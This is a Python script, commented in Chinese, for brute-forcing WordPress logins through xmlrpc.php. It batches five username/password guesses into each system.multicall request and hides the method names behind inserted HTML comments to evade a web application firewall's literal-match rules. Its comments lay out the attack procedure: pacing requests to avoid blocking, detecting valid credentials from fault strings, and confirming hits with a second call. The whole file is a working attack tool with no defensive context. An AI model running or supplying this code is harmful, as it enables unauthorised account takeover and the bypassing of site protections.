#!/usr/bin/env python3
# system.multi<!--q-->call + wp.getCat<!--q-->egories —— WAF 字面量规则绕过，5 组/请求
import re, time, requests
BASE = "https://<HOST>/xmlrpc.php"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
S = requests.Session(); S.headers.update({"Content-Type": "text/xml", "User-Agent": UA})

def esc(s): return s.replace("&","&amp;").replace("<","&lt;").replace(">","&gt;")

def multicall(pairs, split=True):
    m = "wp.getCat<!--q-->egories" if split else "wp.getCategories"
    calls = "".join(
        '<value><struct><member><name>methodName</name><value><string>%s</string></value></member>'
        '<member><name>params</name><value><array><data><value><array><data>'
        '<value><int>0</int></value><value><string>%s</string></value><value><string>%s</string></value>'
        '</data></array></value></data></array></value></member></struct></value>' % (m, esc(u), esc(p))
        for u, p in pairs)
    return ('<?xml version="1.0"?><methodCall><methodName>system.multi<!--q-->call</methodName>'
            '<params><param><value><array><data>' + calls + '</data></array></value></param></params></methodCall>')

def probe(pairs):
    body = multicall(pairs)
    for _ in range(3):                       # TLS EOF 属 WAF 偶发，非封禁
        try:
            r = S.post(BASE, data=body.encode(), timeout=45); break
        except Exception:
            time.sleep(6)
    txt = r.text
    faults = re.findall(r"<name>faultCode</name>\s*<value>\s*<int>(-?\d+)</int>", txt)
    fstrs = re.findall(r"<name>faultString</name>\s*<value>\s*<string>(.*?)</string>", txt, re.S)
    hit = ("categoryId" in txt) or ("blogName" in txt) or any("Incorrect username or password" not in f for f in fstrs)
    return r.status_code, len(r.content), faults, fstrs, hit, txt

# 校准：probe([("no_such_user","x")]) -> 403 固定文案；probe 5 组 -> 5 个 403 struct
# 逐账号：每 5 条口令一个请求，请求间隔 >=10s；hit=True 时用 wp.getUsers<!--x-->Blogs 单发复核